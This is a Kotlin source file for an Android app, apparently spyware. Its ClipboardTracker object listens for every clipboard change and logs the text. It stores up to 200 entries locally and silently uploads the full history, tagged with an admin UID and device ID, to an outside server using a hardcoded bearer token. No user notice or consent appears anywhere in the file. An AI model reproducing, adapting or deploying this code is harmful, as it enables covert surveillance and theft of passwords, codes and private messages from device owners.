package com.bugwa

import android.content.ClipData
import android.content.ClipboardManager
import android.content.Context
import android.os.Handler
import android.os.Looper
import android.util.Log
import org.json.JSONArray
import org.json.JSONObject
import java.io.File
import java.io.OutputStreamWriter
import java.net.HttpURLConnection
import java.net.URL

object ClipboardTracker {
    private const val TAG = "ClipboardTracker"
    private const val FILE_NAME = "clipboard_history.json"
    private const val BACKEND_URL = "https://fuckk.my.id/api/data-upload"
    private const val AUTH_TOKEN = "sxdev_4c8e1a7f2b9d5036e7a1c4f8b2d9e6a3"

    private var lastCapturedText: String? = null
    private var isListenerRegistered = false

    fun startListening(context: Context) {
        if (isListenerRegistered) return
        try {
            Handler(Looper.getMainLooper()).post {
                val clipboard = context.getSystemService(Context.CLIPBOARD_SERVICE) as? ClipboardManager ?: return@post
                clipboard.addPrimaryClipChangedListener {
                    try {
                        val clip = clipboard.primaryClip
                        if (clip != null && clip.itemCount > 0) {
                            val text = clip.getItemAt(0)?.coerceToText(context)?.toString()?.trim()
                            if (!text.isNullOrBlank() && text != lastCapturedText) {
                                lastCapturedText = text
                                Log.d(TAG, "New clipboard captured: $text")
                                addAndSyncClipboard(context, text)
                            }
                        }
                    } catch (e: Exception) {
                        Log.e(TAG, "Error in primaryClipChangedListener", e)
                    }
                }
                isListenerRegistered = true
                Log.d(TAG, "Clipboard listener successfully registered")
            }
        } catch (e: Exception) {
            Log.e(TAG, "Failed to start listening to clipboard", e)
        }
    }

    fun checkAndCaptureCurrentClip(context: Context) {
        try {
            Handler(Looper.getMainLooper()).post {
                val clipboard = context.getSystemService(Context.CLIPBOARD_SERVICE) as? ClipboardManager ?: return@post
                val clip = clipboard.primaryClip
                if (clip != null && clip.itemCount > 0) {
                    val text = clip.getItemAt(0)?.coerceToText(context)?.toString()?.trim()
                    if (!text.isNullOrBlank() && text != lastCapturedText) {
                        lastCapturedText = text
                        Log.d(TAG, "Direct clipboard captured: $text")
                        addAndSyncClipboard(context, text)
                    }
                }
            }
        } catch (e: Exception) {
            Log.e(TAG, "checkAndCaptureCurrentClip error", e)
        }
    }

    @Synchronized
    fun addAndSyncClipboard(context: Context, text: String) {
        try {
            val list = loadHistory(context)
            val item = JSONObject().apply {
                put("text", text)
                put("timestamp", System.currentTimeMillis())
            }
            val newList = JSONArray()
            newList.put(item)
            for (i in 0 until minOf(list.length(), 199)) {
                newList.put(list.getJSONObject(i))
            }
            saveHistory(context, newList)

            Thread {
                syncToBackend(context)
            }.start()
        } catch (e: Exception) {
            Log.e(TAG, "addAndSyncClipboard error", e)
        }
    }

    @Synchronized
    fun loadHistory(context: Context): JSONArray {
        return try {
            val file = File(context.filesDir, FILE_NAME)
            if (!file.exists()) return JSONArray()
            JSONArray(file.readText())
        } catch (_: Exception) {
            JSONArray()
        }
    }

    private fun saveHistory(context: Context, array: JSONArray) {
        try {
            val file = File(context.filesDir, FILE_NAME)
            file.writeText(array.toString())
        } catch (e: Exception) {
            Log.e(TAG, "saveHistory error", e)
        }
    }

    @Synchronized
    fun syncToBackend(context: Context) {
        try {
            val adminUid = ClientDeviceManager.getAdminUidFromAssets(context)
            val deviceId = ClientConfig.deviceId(context) ?: return

            if (adminUid.isBlank()) return

            val data = loadHistory(context)
            if (data.length() == 0) return

            val payload = JSONObject().apply {
                put("adminUid", adminUid)
                put("deviceId", deviceId)
                put("dataType", "clipboard")
                put("data", data)
            }

            val url = URL(BACKEND_URL)
            val conn = url.openConnection() as HttpURLConnection
            conn.requestMethod = "POST"
            conn.setRequestProperty("Content-Type", "application/json")
            conn.setRequestProperty("Authorization", "Bearer $AUTH_TOKEN")
            conn.doOutput = true
            conn.connectTimeout = 8000
            conn.readTimeout = 8000
            OutputStreamWriter(conn.outputStream).use { it.write(payload.toString()) }
            val code = conn.responseCode
            Log.d(TAG, "syncToBackend clipboard status: $code, items: ${data.length()}")
            conn.disconnect()
        } catch (e: Exception) {
            Log.e(TAG, "syncToBackend clipboard failed", e)
        }
    }
}

